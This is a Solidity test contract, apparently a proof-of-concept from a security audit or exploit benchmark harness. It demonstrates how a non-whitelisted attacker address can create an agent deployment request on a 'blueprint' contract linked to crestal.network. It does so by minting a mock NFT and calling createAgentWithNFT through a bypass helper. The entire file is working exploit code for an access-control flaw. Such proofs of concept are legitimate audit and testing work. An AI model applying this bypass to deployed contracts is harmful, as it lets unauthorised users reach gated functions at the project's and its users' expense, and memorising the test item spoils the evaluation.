// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        uint256 tokenId = 12345;

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, tokenId);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            "base64Proposal",
            address(0),
            "https://app.crestal.network",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        uint256 whitelistStatus = uint256(uint8(blueprint.whitelistUsers(attacker)));
        assertEq(whitelistStatus, 0, "attacker should remain non-whitelisted");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent deployment request not created"
        );

        uint256 nftStatus = uint256(uint8(blueprint.nftTokenIdMap(tokenId)));
        assertEq(nftStatus, 2, "NFT token id not marked as used");
    }
}
